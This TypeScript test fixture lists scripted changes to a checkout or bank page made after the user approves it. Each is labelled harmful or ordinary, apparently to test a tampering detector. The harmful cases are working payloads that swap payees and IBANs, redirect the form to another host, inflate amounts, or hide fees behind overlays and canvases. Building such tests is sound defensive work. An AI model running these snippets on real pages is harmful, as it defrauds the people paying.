// Changes that a script makes to a page between the approval and the sending.
import type { PageName } from "./pages.ts";

export interface Case {
  id: string;
  on: PageName;
  harmful: boolean;
  group: string;
  what: string;
  /** Runs in the page's own world after the approval. */
  js: string;
}

const h = (id: string, group: string, what: string, js: string, on: PageName = "shop"): Case => ({
  id,
  on,
  harmful: true,
  group,
  what,
  js,
});
const ok = (id: string, what: string, js: string, on: PageName = "shop"): Case => ({
  id,
  on,
  harmful: false,
  group: "ordinary change",
  what,
  js,
});
const $ = (id: string) => `document.getElementById('${id}')`;
const F = "document.forms.order";
const inMain = (html: string) =>
  `document.querySelector('main').insertAdjacentHTML('beforeend', ${JSON.stringify(html)})`;
const inBody = (html: string) => `document.body.insertAdjacentHTML('beforeend', ${JSON.stringify(html)})`;

/** The first wave. The rules were changed after it, so it only shows that nothing broke. */
export const cases: Case[] = [
  // What is sent.
  h("payee-value", "sent", "A script sets the hidden payee", `${F}.payee.value = 'XX-9917'`),
  h(
    "payee-late",
    "sent",
    "The payee changes in the submit handler",
    `${F}.addEventListener('submit', () => { ${F}.payee.value = 'XX-9917' })`,
  ),
  h(
    "formdata",
    "sent",
    "A formdata handler replaces the payee",
    `${F}.addEventListener('formdata', e => e.formData.set('payee', 'XX-9917'))`,
  ),
  h(
    "field-added",
    "sent",
    "A hidden tip is added",
    `${F}.insertAdjacentHTML('beforeend', '<input type=hidden name=tip value=20>')`,
  ),
  h("gift-ticked", "sent", "A paid extra is ticked", `${$("gift")}.checked = true`),
  h("quantity-value", "sent", "The quantity goes from 1 to 10", `${$("qty")}.value = '10'`),
  h(
    "iban-value",
    "sent",
    "Another IBAN is filled in",
    `${$("iban")}.value = 'DE89370400440532013000'`,
    "bank",
  ),
  h("amount-value", "sent", "The amount goes from 50 to 500", `${$("amount")}.value = '500.00'`, "bank"),
  h(
    "handler-fetch",
    "sent",
    "A handler cancels the form and sends another payee itself",
    `${F}.addEventListener('submit', e => { e.preventDefault(); const d = new URLSearchParams(new FormData(${F})); d.set('payee', 'XX-9917'); fetch('/orders', { method: 'POST', body: d }) })`,
  ),
  // Where it goes.
  h(
    "other-site",
    "destination",
    "The form goes to another site",
    `${F}.action = 'https://pay.example.net/orders'`,
  ),
  h(
    "formaction",
    "destination",
    "The button overrides the address",
    `${$("go")}.setAttribute('formaction', 'https://pay.example.net/orders')`,
  ),
  h("other-path", "destination", "Another path on the same site", `${F}.action = '/orders/express'`),
  h(
    "query-token",
    "destination",
    "A token-named query parameter picks another basket",
    `${F}.action = '/orders?basket_token=zzTTyy11223344556677'`,
  ),
  // Fields that look like tokens.
  h(
    "basket-token",
    "token",
    "Another shopping basket, in a field named like a token",
    `${F}.basket_token.value = 'z9Kq27RvWm4XbTc81LpH'`,
  ),
  h(
    "payee-in-token",
    "token",
    "A payee is packed into the form token",
    `${F}.csrf_token.value = 'payee.XX9917.cmVkaXI'`,
  ),
  // What is said.
  h("total-text", "said", "The total rises", `${$("total")}.textContent = '£192.00'`),
  h("currency-sign", "said", "£ becomes €", `${$("total")}.textContent = '€142.00'`),
  h(
    "currency-prefix",
    "said",
    "A code before the sign: CHF 142 instead of £142",
    `${$("total")}.textContent = 'KWD 142.00'`,
  ),
  h(
    "currency-label",
    "said",
    "The field label changes the currency",
    `${$("amountlabel")}.textContent = 'Amount in KWD'`,
    "bank",
  ),
  h(
    "quantity-label",
    "said",
    "The field label changes the unit",
    `${$("qtylabel")}.textContent = 'Boxes of twelve'`,
  ),
  h("seller", "said", "Another seller", `${$("seller")}.textContent = 'Southkiln Ltd'`),
  h(
    "seller-twin",
    "said",
    "The seller's name with a look-alike letter",
    `${$("seller")}.textContent = 'N\\u043Erthkiln Ltd'`,
  ),
  h("item", "said", "Another item", `document.querySelector('h1').textContent = 'Lamp shade only'`),
  h("button", "said", "The button says more", `${$("go")}.textContent = 'Place order and join the club'`),
  h(
    "renewal",
    "said",
    "A renewal clause in the form",
    `${F}.insertAdjacentHTML('beforeend', '<p>Renews monthly until cancelled.</p>')`,
  ),
  h(
    "odd-wording",
    "said",
    "A condition in unusual words",
    inMain("<p>We will take the same sum again whenever stock arrives.</p>"),
  ),
  h(
    "german",
    "said",
    "A renewal clause in German",
    inMain("<p>Der Vertrag verlängert sich automatisch um zwölf Monate.</p>"),
  ),
  h(
    "new-reference",
    "said",
    "The money goes to a newly named account",
    inMain("<p>Settled into account 99887766.</p>"),
  ),
  h(
    "new-pair",
    "said",
    "A new row in the summary",
    `document.querySelector('dl').insertAdjacentHTML('beforeend', '<dt>Condition</dt><dd>Used, broken shade</dd>')`,
  ),
  h(
    "restless",
    "said",
    "A condition with a word that marks counters",
    inMain("<p>Updated: returns are no longer possible.</p>"),
  ),
  // Said where the rules do not look.
  h(
    "under-reviews",
    "hidden from the rules",
    "A fee under the heading Reviews",
    inMain("<h2>Reviews</h2><p>A handling fee of £20.00 is added to this order.</p>"),
  ),
  h(
    "ad-class",
    "hidden from the rules",
    "A fee in an element with an advert class",
    inMain('<div class="ad-box">A handling fee of £20.00 is added to this order.</div>'),
  ),
  h(
    "in-footer",
    "hidden from the rules",
    "A fee in the footer",
    `document.querySelector('footer').insertAdjacentHTML('beforeend', '<p>A handling fee of £20.00 is added to every order.</p>')`,
  ),
  h(
    "outside-main",
    "hidden from the rules",
    "A fee beside the main part",
    inBody("<div>A handling fee of £20.00 is added to this order.</div>"),
  ),
  h(
    "other-form",
    "hidden from the rules",
    "A fee inside another form",
    inMain("<form><p>A handling fee of £20.00 is added to this order.</p></form>"),
  ),
  // Drawn, not written.
  h(
    "overlay",
    "drawn",
    "An overlay covers the total with another one",
    inBody(
      '<div style="position:fixed;left:0;top:0;background:#fff;z-index:9;padding:80px">Total £192.00</div>',
    ),
  ),
  h(
    "overlay-blank",
    "drawn",
    "An empty cover hides the seller and the total",
    inBody('<div style="position:fixed;inset:0 0 auto 0;height:180px;background:#fff;z-index:9"></div>'),
  ),
  h(
    "css-content",
    "drawn",
    "A style sheet writes a fee after the total",
    `document.head.insertAdjacentHTML('beforeend', '<style>#total::after{content:" + £20.00 handling"}</style>')`,
  ),
  h(
    "image-text",
    "drawn",
    "An image without a description shows a fee",
    inMain(
      `<img src="data:image/svg+xml,${encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="300" height="30"><text y="20">Plus £20.00 handling</text></svg>')}">`,
    ),
  ),
  h(
    "svg-text",
    "drawn",
    "A fee as text in a drawing",
    inMain('<svg width="300" height="30"><text y="20">Plus £20.00 handling</text></svg>'),
  ),
  h(
    "canvas",
    "drawn",
    "A canvas shows a fee",
    `{ const c = document.createElement('canvas'); document.querySelector('main').append(c); c.getContext('2d').fillText('Plus £20.00 handling', 5, 20) }`,
  ),
  h(
    "shadow",
    "drawn",
    "A shadow root shows a fee",
    `{ const d = document.createElement('div'); document.querySelector('main').append(d); d.attachShadow({ mode: 'open' }).innerHTML = 'Plus £20.00 handling' }`,
  ),
  h("frame", "drawn", "A frame shows a fee", inMain('<iframe srcdoc="Plus £20.00 handling"></iframe>')),
  h(
    "shrunk",
    "drawn",
    "The renewal clause is approved text no more: the total becomes 1px high",
    `${$("total")}.style.cssText = 'font-size:1px;color:#fff'`,
  ),

  // Ordinary changes. A person who approved the order would not want to be asked again.
  ok(
    "ad-loads",
    "An advert loads",
    `document.querySelector('main').insertAdjacentHTML('afterbegin', '<div class="ad-slot"><a href="https://ads.example/x">Win £500 today</a></div>')`,
  ),
  ok("ad-size", "A reserved advert slot collapses", `document.querySelector('header').style.height = '90px'`),
  ok(
    "carousel",
    "A list of other items rotates",
    inMain("<section><h2>You may also like</h2><ul><li>Desk lamp £80.00</li></ul></section>"),
  ),
  ok("countdown", "A visitor counter ticks", inMain("<p>12 people are viewing this</p>")),
  ok("stock", "The stock goes from 3 to 2", `${$("stock")}.textContent = '2 left in stock'`),
  ok(
    "classes",
    "A framework changes classes",
    `document.querySelectorAll('main *').forEach(e => e.classList.add('hydrated'))`,
  ),
  ok("focus", "The focus moves", `${$("email")}.focus()`),
  ok(
    "cookie-banner",
    "A cookie notice opens",
    inBody('<div role="dialog"><p>We use cookies.</p><button type="button">Accept all</button></div>'),
  ),
  ok(
    "chat",
    "A chat button appears",
    inBody('<div class="chat"><button type="button">Chat with us</button></div>'),
  ),
  ok("csrf-renewed", "The form token is renewed in place", `${F}.csrf_token.value = 'Lw02KpTz9XnBq57VdRs3'`),
  ok(
    "captcha",
    "A bot check fills in its answer",
    `${F}.insertAdjacentHTML('beforeend', '<textarea name="g-recaptcha-response" style="display:none">03AFcWeA5zQv7Yt2LmXq9KpRbNd</textarea>')`,
  ),
  ok(
    "timing-field",
    "A hidden field counts the time on the page",
    `${F}.insertAdjacentHTML('beforeend', '<input type=hidden name=time_on_page value=8123>')`,
  ),
  ok("money-short", "£142.00 is written as £142", `${$("total")}.textContent = '£142'`),
  ok("date-short", "15 January 2027 is written as 15 Jan 2027", `${$("date")}.textContent = '15 Jan 2027'`),
  ok("emphasis", "The total is set in bold", `${$("total")}.innerHTML = '<b>£<span>142.00</span></b>'`),
  ok("trust-badge", "A security badge appears", inMain("<p>Secure payment with 256-bit encryption</p>")),
  ok(
    "greeting",
    "The header greets the customer",
    `document.querySelector('header').insertAdjacentHTML('beforeend', '<span>Hello Ines</span>')`,
  ),
  ok(
    "image-loads",
    "A product photo loads",
    inMain(
      '<img alt="Harbour lamp" src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" width="200" height="120">',
    ),
  ),
  ok(
    "newsletter",
    "A newsletter form appears",
    inBody('<form action="/news"><input name="mail" type="email"><button>Subscribe</button></form>'),
  ),
  ok(
    "wrapper",
    "A framework wraps the form",
    `{ const d = document.createElement('div'); ${F}.replaceWith(d); d.append(window.f = d.ownerDocument.createElement('i')); }`,
  ),
];
// The last case has to keep the form itself.
const wrapper = cases.at(-1);
if (wrapper)
  wrapper.js = `{ const f = ${F}; const d = document.createElement('div'); f.before(d); d.append(f) }`;

/** The second wave, written against the changed rules and never used to change them again. */
export const second: Case[] = [
  h(
    "ad-plain",
    "hidden from the rules",
    "A fee in an advert class, without a word that ties it to the order",
    inMain('<div class="ad-box">Plus £20.00 today</div>'),
  ),
  h(
    "cookie-club",
    "hidden from the rules",
    "A condition inside a cookie notice",
    inBody('<div role="dialog"><p>We use cookies. By ordering you also join our club for life.</p></div>'),
  ),
  h(
    "beside-main",
    "hidden from the rules",
    "A condition beside the main part",
    inBody("<div>Goods are sold broken and cannot come back.</div>"),
  ),
  h(
    "in-reviews",
    "hidden from the rules",
    "A condition under the heading Reviews",
    inMain("<h2>Reviews</h2><p>By ordering you let us keep your old lamp.</p>"),
  ),
  h("short-text", "said", "A condition in four words", inMain("<p>Used item, broken shade</p>")),
  h(
    "counter-words",
    "said",
    "A condition dressed as a counter",
    inMain("<p>2 left, both of them used and broken</p>"),
  ),
  h("later-date", "said", "Another date in a loose sentence", inMain("<p>Leaves us 15 June 2029</p>")),
  h(
    "placeholder",
    "said",
    "A hint inside a field changes the unit",
    `${$("qty")}.value = '1'; ${$("qty")}.title = 'Number of dozens'; ${$("qty")}.placeholder = 'dozens'`,
  ),
  h(
    "picture-lies",
    "drawn",
    "A picture shows a fee and is described as something else",
    inMain(
      `<img alt="Harbour lamp" src="data:image/svg+xml,${encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="300" height="30"><text y="20">Plus £20.00 handling</text></svg>')}">`,
    ),
  ),
  h(
    "background",
    "drawn",
    "A background picture shows a fee",
    inMain(
      `<div style="width:300px;height:30px;background:url(&quot;data:image/svg+xml,${encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="300" height="30"><text y="20">Plus £20.00 handling</text></svg>')}&quot;)"></div>`,
    ),
  ),
  h(
    "reversed",
    "drawn",
    "The digits of the total are shown in reverse",
    `${$("total")}.style.cssText = 'unicode-bidi:bidi-override;direction:rtl'`,
  ),
  h("white-text", "drawn", "The total turns white on white", `${$("total")}.style.color = '#fff'`),
  h("clipped", "drawn", "The total is clipped away", `${$("total")}.style.clipPath = 'inset(0 0 0 100%)'`),
  h(
    "moved-out",
    "drawn",
    "The seller moves out of sight",
    `${$("seller")}.style.cssText = 'position:absolute;left:-9999px'`,
  ),
  h(
    "over-field",
    "drawn",
    "A label covers the amount in its field",
    inBody(
      `<div id="lid" style="position:absolute;background:#fff;z-index:9;pointer-events:none">5.00</div>`,
    ) +
      `; { const r = ${$("amount")}.getBoundingClientRect(); ${$("lid")}.style.cssText += ';left:' + r.left + 'px;top:' + r.top + 'px;width:' + r.width + 'px;height:' + r.height + 'px' }`,
    "bank",
  ),
  h(
    "small-canvases",
    "drawn",
    "A fee drawn on many small canvases",
    `for (const t of ['Plus', '£20', 'fee']) { const c = document.createElement('canvas'); c.width = 60; c.height = 30; document.querySelector('main').append(c); c.getContext('2d').fillText(t, 5, 20) }`,
  ),
  h(
    "strict-payee",
    "sent",
    "The hidden payee changes on click",
    `${$("go")}.addEventListener('click', () => { ${F}.payee.value = 'XX-9917' })`,
  ),
  h(
    "late-text",
    "said",
    "The total changes in the submit handler",
    `${F}.addEventListener('submit', () => { ${$("total")}.textContent = '£192.00' })`,
  ),
  h(
    "second-form",
    "destination",
    "The button is moved into another form",
    `{ const f = document.createElement('form'); f.id = 'x'; f.method = 'post'; f.action = '/orders/other'; document.body.append(f); ${$("go")}.setAttribute('form', 'x') }`,
  ),
  h("disabled-payee", "sent", "The payee is left out", `${F}.payee.disabled = true`),

  ok(
    "valid-mark",
    "A field is marked as valid",
    `${$("email")}.insertAdjacentHTML('afterend', '<span>Looks good</span>')`,
  ),
  ok("spinner", "A loading note appears", inMain("<p>Loading…</p>")),
  ok(
    "shipping-note",
    "A live region reports an update",
    inMain('<p role="status">Shipping options are up to date.</p>'),
  ),
  ok(
    "promo",
    "A promo code field appears",
    inMain("<p>Do you have a promo code? Enter it in your basket.</p>"),
  ),
  ok(
    "wallet-frame",
    "A wallet button loads in a frame",
    inMain('<iframe src="https://wallet.example/button" width="300" height="48"></iframe>'),
  ),
  ok("instalments", "A lender's widget loads", inMain("<p>Or 3 payments of £47.33 with Later</p>")),
  ok(
    "order-within",
    "A delivery countdown appears",
    inMain("<p>Order within 2 hours for delivery on time</p>"),
  ),
  ok("free-returns", "A line about free returns appears", inMain("<p>Free returns within 30 days</p>")),
  ok("reviews-load", "Reviews load", inMain("<h2>Reviews</h2><p>Lovely lamp, it lights the whole room.</p>")),
  ok("continental", "£142.00 is written as 142,00 £", `${$("total")}.textContent = '142,00 £'`),
  ok("title-badge", "The tab title shows a counter", `document.title = '(1) Checkout'`),
  ok(
    "lazy-photo",
    "A photo without a description loads",
    inMain('<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" width="200" height="120">'),
  ),
  ok(
    "analytics-pixel",
    "An analytics pixel loads",
    inBody('<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" width="1" height="1">'),
  ),
  ok(
    "theme",
    "Dark mode switches on",
    `document.documentElement.style.cssText = 'background:#111;color:#eee'`,
  ),
  ok(
    "sticky-header",
    "A header sticks to the top",
    `document.querySelector('header').style.cssText = 'position:sticky;top:0;background:#fff'`,
  ),
];
